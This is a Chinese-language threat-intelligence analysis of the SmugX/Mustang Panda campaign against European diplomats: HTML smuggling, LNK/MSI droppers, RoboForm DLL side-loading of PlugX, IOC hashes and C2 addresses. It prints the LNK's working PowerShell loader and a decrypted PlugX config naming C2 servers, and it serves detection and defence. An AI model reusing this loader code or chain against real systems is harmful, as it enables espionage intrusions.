# [APT] Mustang Panda SmugX外交议程HTML走私ZIP诱点LNK侧加载PlugX

* **攻击类型**：国家级鱼叉式网络钓鱼与客户端无网络特征投递（HTML Smuggling 本地 Blob 释放 ZIP / JS → 恶意 `.lnk` / `.msi` → 合法白程序 DLL 侧加载植入 PlugX 远控后门 + 远程像素追踪文档侦察）
* **活跃时间与地区**：至少自 2022 年 12 月起持续活跃至 2023 年 7 月（本地关联延续实样捕获于 2026 年 5 月） · 欧洲多国外交部及驻外使馆（东欧为主，包括匈牙利外交部、塞尔维亚驻布达佩斯大使馆、瑞典欧盟理事会轮值主席国议程、法欧-拉共体峰会相关外交机构等）
* **涉事软件与样本**：
  * **威胁组织与家族名**：SmugX 行动（与 RedDelta、Mustang Panda / Earth Preta 高度关联）；最终载荷为 **PlugX** 远控木马（Check Point 检测名 `APT.Wins.MustangPanda.AP`、`APT.Win.PlugX.O` / `Q` / `R`）
  * **伪装载体与诱饵文件名**：
    * 侦察文档：`China Tries to Block Prominent Uyghur Speaker at UN.docx`（远程 1x1 像素追踪外链 `https://www.jcswcd[.]com/?wd=cqyahznz`）
    * 外交议程压缩包 / 文档诱饵：`Draft Prague Process Action Plan_SOM_EN`、`2262_3_PrepCom_Proposal_next_meeting_26_April`、`Comments FRANCE – EU-CELAC Summit – May 4`、`202305 Indicative Planning RELEX`（`202305 Indicative Planning RELEX.pdf`）、`China jails two human rights lawyers for subversion`
    * 阶段载荷与被劫持白程序：`tmp.zip` / `tmp<random_number>.zip`、合法 RoboForm 组件 `robotaskbaricon.exe` / `passwordgenerator.exe`（v9.3.7 以前版本存在侧加载缺陷，官方于 2022 年 11 月 1 日发布 9.3.7 修复）、恶意侧加载 DLL `RoboForm.dll`、RC4 加密载荷 `data.dat`、自毁清理批处理 `del_RoboTask Update.bat`、注册表 `Run` 键 `RoboForm Update`
    * 驻留路径：`C:\Users\<username>\VirtualFile`、`C:\Users\Public\VirtualFile`、`C:\Users\<username>\SamsungDriver`、`C:\Users\Public\SamsungDriver`、`C:\Users\Public\SecurityScan`
  * **C&C 与基础设施**：IP `62.233.57[.]136`（HTTPS 443 端口，TLS 证书 Common Name 指向 RedDelta/Mustang Panda 关联 IP `45.134.83[.]29`）、`45.90.58[.]69`、`217.12.207[.]164`、`152.152.12[.]12`；域名 `jcswcd[.]com`、`newsmailnet[.]com`
  * **关键 IOC 哈希（SHA-256）**：
    * HTML 走私文件：`edb5d4b454b6c7d3abecd6de7099e05575b8f28bb09dfc364e45ce8c16a34fcd`、`736451c2593bc1601c52b45c16ad8fd1aec56f868eb3bba333183723dea805af`、`0e4b81e04ca77762be2afb8bd451abb2ff46d2831028cde1c5d0ec45199f01a1`、`989ede1df02e4d9620f6caf75a88a11791d156f62fdea4258e12d972df76bc05`、`10cad59ea2a566597d933b1e8ba929af0b4c7af85481eacaab708ef4ddf6e0ee`、`c96723a68fc939c835578ff746f7d4c5371cb82a9c0dffe360bb656acea4d6e1`、`9ce5abd02d397689d99f62dfbd2a6a396876c6629cb5db453f1dcbbc3465ac9a`
    * 归档 ZIP：`5f751fb287db51f79bb6df2e330a53b6d80ef3d2af93f09bb786b62e613514db`、`baca1159acc715545a787d522950117eae5b7dc65efacfe86383f62e6b9b59d3`、`720a70ca6ee1fbaf06c7cb60d14e27391130407e34e13a092d19f1df2c9c6d05`、`460c459db77c5625ed1c029b2dd6c6eae5e631b81a169494fb0182d550769f76`、`277390cc50e00f52e76a6562e6e699b0345497bd1df26c7c41bd56da5b6d1347`
    * JavaScript：`3c6ace055527877778d989f469a5a70eb5ef7700375b850f0b1b8414151105ee`、`27a61653ce4e503334413cf80809647ce5dca02ff4aea63fb3a39bc62c9c258c`、`ce308b538ff3a0be0dbcee753db7e556a54b4aeddbddd0c03db7126b08911fe2`
    * MSI：`fd0711a50c8af1dbc5c7ba42b894b2af8a2b03dd7544d20f5a887c93b9834429`、`3489955d23e66d6f34b3ada70b4d228547dbb3ccb0f6c7282553cbbdeaf168cb`、`04b99518502774deb4a9d9cf6b54d43ff8f333d8ec5b4b230c0e995542bb2c61`、`bd3881964e351a7691bfc7e997e8a2c8ce4a8e26b79e3712d0cbdc484a5646b6`、`ea2869424df2ffbb113017d95ae48ae8ed9897280fd21b26e046c75b3e43b25a`
    * 恶意 `RoboForm.dll`：`b00c252a60171f33e32e64891ffe826b8a45f8816acf778838d788897213a405`、`2bc30ced135acd6a506cfb557734407f21b70fecd2f645c5b938e14199b24f1e`、`0d13a503d86a6450f71408eb82a196718324465744bf6b8c4e0a780fd5be40c0`、`0bdfb922a39103658195d1d37ff584d24f7bd88464e7a119e86d6e3579958cc1`、`a0879dd439c7f1ed520aad0c309fe1dbf1a2fc41e2468f4174489a0ec56c47c7`、`bddbc529f23ab6b865bc750508403ef57c8cf77284d613d030949bd37078d880`、`4547914e17c127d9b53bbc9d44de0e5b867f1a86d2e5ede828cd3188ed7fe838`、`0032d5430f1b5fcfb6a380b4f1d226b6b919f2677340503f04df04235409b2d0`
    * 加密与解密后 PlugX 载荷：`62c2e246855d589eb1ec37a9f3bcc0b6f3ba9946532aff8a39a4dc9d3a93f42c`（加密）等 7 个及 `8ea34b85dd4fb64f7e6591e4f1c24763fc3421caa7c0f0d8350c67b9bafa4d32`（解密）等 6 个
    * 关联本地实样：`Energy_Infrastructure_Situation_Note _Tehran_Province_2026.lnk`（SHA-256：`a95e3857e2f32c2a9c23accadebc1ad6aabf73fed9d63c792d69122d9ec6726d`，2026-05-24）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（外交议程鱼叉邮件与远程像素侦察投递）

* **行为序列与强迫交互**：
  1. **事前侦察（Pixel Tracking）**：攻击者向目标投递带有远程图像引用的 `.docx` 侦察文档（如 `China Tries to Block Prominent Uyghur Speaker at UN.docx`）。当受害者打开文档时，Word 自动请求 `https://www.jcswcd[.]com/?wd=cqyahznz` 上的 1×1 透明像素图，攻击者服务器随即记录目标 IP、User-Agent 与查阅时间，用以确认目标是否活跃及所处网络环境。
  2. **外交议程定制鱼叉投递**：针对欧洲（尤其是东欧）外交部与使馆人员，发送伪装成外交公函、欧盟理事会轮值主席国优先事项、布拉格进程行动计划草案或会议邀请函的鱼叉邮件，邮件附件为经过混淆的 `.html` 文件（而非直接携带 `.exe` 或 `.zip` 附件，以绕过邮件网关扫描）。
  3. **2026 年本地实样同源延续**：在 2026 年 5 月 24 日捕获的 Mustang Panda 延续实样中，攻击者转而使用地缘能源危机主题 `Energy_Infrastructure_Situation_Note _Tehran_Province_2026.lnk`（2,188 字节）配合同级掩护 PDF（`THB8b9i2y3DhpRH9W2ErvHlZ.pdf`）打包投递。
* **真实诱骗原话 / 界面文案**：

> **【原始权威报告披露外文诱饵文档与文件命名】**
> * 侦察文档标题：`"China Tries to Block Prominent Uyghur Speaker at UN.docx"`（直译：中国试图在联合国阻挠著名维吾尔族发言人.docx）
> * 外交议程与新闻诱饵归档名：
>   * `"Draft Prague Process Action Plan_SOM_EN"`（直译：布拉格进程行动计划草案_SOM_英文版）
>   * `"2262_3_PrepCom_Proposal_next_meeting_26_April"`（直译：2262_3_筹备委员会_4月26日下次会议提案）
>   * `"Comments FRANCE – EU-CELAC Summit – May 4"`（直译：法国关于5月4日欧盟-拉共体峰会的意见）
>   * `"202305 Indicative Planning RELEX"`（直译：2023年5月欧盟对外关系组 RELEX 指示性规划）
>   * `"China jails two human rights lawyers for subversion"`（直译：中国以颠覆罪判处两名维权律师监禁）
> * 涵盖高仿真公文内容主题：塞尔维亚驻布达佩斯大使馆公函、瑞典担任欧盟理事会轮值主席国优先事项文件、匈牙利外交部外交会议邀请函

#### 阶段 2：诱导打开 HTML 触发浏览器本地走私落地（HTML Smuggling）

* **行为序列与强迫交互**：
  1. 受害者双击邮件附件中的 `.html` 文件，本地默认浏览器打开页面并立即执行内嵌的混淆 JavaScript 代码（运行前先通过 `navigator.userAgent`、`navigator.plugins`、`navigator.mimeTypes`、`navigator.languages` 等指纹检测规避自动化沙箱与无头浏览器）。
  2. **第一条走私链（ZIP + LNK）**：JavaScript 在浏览器内存中使用 `window.atob` 解码隐匿的数据块并构造 `application/zip` 类型的 `Blob` 对象，动态创建隐藏的 `<a>` 元素并结合 `URL.createObjectURL` 与 `download` 属性（旧版 IE/Edge 则调用 `navigator.msSaveOrOpenBlob`），随后通过 JS 代码自动调用 `.click()` 模拟用户点击，将带有外交议程名称的 ZIP 压缩包静默写入受害者浏览器的默认 `Downloads`（下载）目录，彻底绕过网络边界网关对 ZIP/可执行文件的检测。
  3. **第二条走私链（JS + MSI）**：另一种变体通过相同的 HTML Smuggling 机制在浏览器本地直接落地一个 `.js` 文件，诱导受害者运行后由 `.js` 从攻击者服务器下载并执行恶意 `.msi` 安装包。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（HTML Smuggling 浏览器端自动化下载机制）】**
> * The way HTML Smuggling is utilized in the SmugX campaign results in the download of either a JavaScript or a ZIP file. ... Finally, the code invokes the click action, which simulates a user clicking on the link, and initiates the file download.（SmugX 行动中 HTML 走私的运作方式会在本地触发 JavaScript 或 ZIP 文件的下载……最终代码调用 click 动作模拟用户点击链接，直接发起文件下载。）

![阶段 2 实景（报告原图）：SmugX 混淆 HTML Smuggling 脚本源码截图，展示 Blob 构造、atob 解码、msSaveOrOpenBlob/createObjectURL 自动点击下载及浏览器环境指纹检测逻辑](../assets/report_screenshots/p5_apt/research-checkpoint-com-58e58cd8f2_7bf09256.png)

#### 阶段 3：端内双击恶意 LNK / MSI 触发白加黑 DLL 侧加载与伪装文件障眼

* **行为序列与强迫交互**：
  1. **ZIP + LNK 链路**：受害者打开下载好的外交议程 ZIP 包，双击内部伪装成会议文档的 `.lnk` 快捷方式文件。该 `.lnk` 静默调用 PowerShell，按文件名长度定位自身并从字节偏移 `008192` 处切出内嵌压缩包写入 `%temp%\tmp.zip`（或 `tmp<random_number>.zip`），利用 `Expand-Archive` 解压出三个文件后删除 `tmp.zip`，紧接着执行合法程序：
     * 被劫持的合法白程序：`robotaskbaricon.exe` 或 `passwordgenerator.exe`（RoboForm 组件）；
     * 恶意加载器 DLL：`RoboForm.dll`；
     * 加密主载荷：`data.dat`。
  2. **JS + MSI 链路**：受害者执行走私落地的 `.js` 文件后，远程下载的 `.msi` 在 `%appdata%\Local` 下新建文件夹并释放上述同一套三件套（合法白程序 + 恶意 DLL + 加密载荷）并启动白程序。
  3. **前台障眼 PDF 掩护（部分样本）**：部分 PlugX 配置包含 `document_name` 字段（如 `"202305 Indicative Planning RELEX.pdf"`），木马会在后台将伪装外交 PDF 写入 `%temp%` 并调用系统阅读器打开，转移受害者注意力。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（LNK 与 MSI 触发执行机制）】**
> * In the first scenario, the HTML smuggles a ZIP archive that contains a malicious LNK file that runs PowerShell. The PowerShell extracts a compressed archive embedded within the lnk file and saves it to the `%temp%` directory.（在第一种场景中，HTML 走私一个包含恶意 LNK 文件的 ZIP 归档，LNK 运行 PowerShell；PowerShell 从 LNK 文件内部提取嵌入的压缩归档并保存到 `%temp%` 目录。）

#### 阶段 4：内存解密 RC4 载荷、注册表驻留与 PlugX 远控窃密

* **行为序列与强迫交互**：
  1. **DLL 侧加载与内存解密**：合法程序 `passwordgenerator.exe` / `robotaskbaricon.exe` 启动后自动侧加载同目录下的恶意 `RoboForm.dll`，由后者使用硬编码密钥对 `data.dat` 执行 **RC4 解密**（区别于既往 PlugX 常见的简单 XOR 加密）并直接在内存中反射加载 PlugX 远控木马。
  2. **隐藏目录迁移与注册表持久化**：PlugX 首次运行后将合法程序与恶意 DLL 复制到新建的隐藏目录（如 `C:\Users\Public\VirtualFile`、`C:\Users\Public\SamsungDriver`、`C:\Users\Public\SecurityScan`），将加密载荷存入另一隐藏文件夹，并在注册表 `Run` 键添加名为 `RoboForm Update` 的自启动项指向该合法程序；随后以特定命令行参数二次拉起自身，专职执行与 C&C（如 `62.233.57[.]136:443` HTTPS）的通信。
  3. **模块化远控窃密与应急自毁**：PlugX 加载模块化插件窃取外交机密文件、屏幕截图、记录击键并执行任意远控命令。当攻击者察觉研究机构分析其样本时，通过 C&C 下发批处理脚本 `del_RoboTask Update.bat`，彻底清除合法宿主程序、PlugX 加载器 DLL、`RoboForm Update` 注册表启动项并自删除，抹除取证痕迹。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的前端界面提示文案（后台静默驻留与通信）。

---

### 真实样本静态逆向与代码对抗特征

1. **SmugX 恶意 LNK 提取的 PowerShell 载荷代码（Check Point 披露）**：
   * 从指定字节长度的 `.lnk` 中切片偏移 `008192` 起的内嵌 ZIP 至 `%temp%\tmp.zip`，解压并运行合法 `passwordgenerator.exe` 触发侧加载：
   ```powershell
   $obf_lnkpath = Get-ChildItem *.lnk | where-object {$_.length -eq 00824235} | Select-Object -ExpandProperty FullName;
   $obf_file = [system.io.file]::ReadAllBytes($obf_lnkpath);
   $obf_path = 'C:\Users\User\AppData\Local\Temp\tmp.zip';
   $obf_path = [Environment]::ExpandEnvironmentVariables($obf_path);
   $obf_dir = [System.IO.Path]::GetDirectoryName($obf_path);
   [System.IO.File]::WriteAllBytes($obf_path, $obf_file[008192..($obf_file.length)]);
   cd $obf_dir;
   Expand-Archive -Path $obf_path -DestinationPath . -EA SilentlyContinue -Force | Out-Null;
   Remove-Item -Path $obf_path -EA SilentlyContinue -Force | Out-Null;
   & .\passwordgenerator.exe
   ```
2. **PlugX RC4 加密配置结构（Check Point 解密还原）**：
   * 加密配置位于数据节区，密钥前置拼接在配置头部（不再硬编码于解密函数内部），解密后可见 `campaign_id`、`document_name` 诱饵路径及 C&C 列表：
   ```json
   {
       "str_one": "",
       "str_two": "TwGd6YGGI",
       "campaign_id": "test3",
       "document_name": "202305 Indicative Planning RELEX.pdf",
       "ips": [
           {"ip": "62.233.57.136", "port": 443, "is_https": 1},
           {"ip": "62.233.57.136", "port": 443, "is_https": 1},
           {"ip": "62.233.57.136", "port": 443, "is_https": 1}
       ]
   }
   ```
3. **关联本地已归档 Mustang Panda LNK 实样（`a95e3857`，2026-05-24）**：
   * **原始诱饵名**：`Energy_Infrastructure_Situation_Note _Tehran_Province_2026.lnk`（首次捕获 `2026-05-24`）。
   * **二进制实测结构**：标准 Windows Shell Link 文件（魔数 `4c000000`，体积 `2,188` 字节），静态明文行为串检出 `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` 命令行执行入口。
   * **归档记录的同源投递链**：关联情报样本记录显示该 LNK 通过偏移 `$yyjsvord=795` 从父级同名 ZIP 切片 `1,511,424` 字节写入 `%LOCALAPPDATA%\npbhwucj.lv`，调用 Windows 原生 `tar -xvf` 解压至 GUID 目录 `1HFJAOT7-21WC-0KRF-50GV-JW8KN1HPZC9K`，`Sleep -Seconds 5` 后拉起 `ErsChk.exe` 侧加载并配合掩护文档 `THB8b9i2y3DhpRH9W2ErvHlZ.pdf`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Check Point Research: SmugX HTML Smuggling Targeting Europe](https://research.checkpoint.com/2023/chinese-threat-actors-targeting-europe-in-smugx-campaign)
* **真实下载样本**：
  * **Mustang Panda (Earth Preta) `Energy_Infrastructure_Situation_Note _Tehran_Province_2026.lnk`**（`2026-05-24` · live_malwarebazaar）：SHA-256 `a95e3857e2f32c2a9c23accadebc1ad6aabf73fed9d63c792d69122d9ec6726d` | 样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MustangPanda_(Earth_Preta)_a95e3857e2f3_a95e3857e2f32c2a9c23accadebc1ad6aabf73fed9d63c792d69122d9ec6726d.zip`；解包载荷：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MustangPanda_(Earth_Preta)_a95e3857e2f32c2a.lnk`
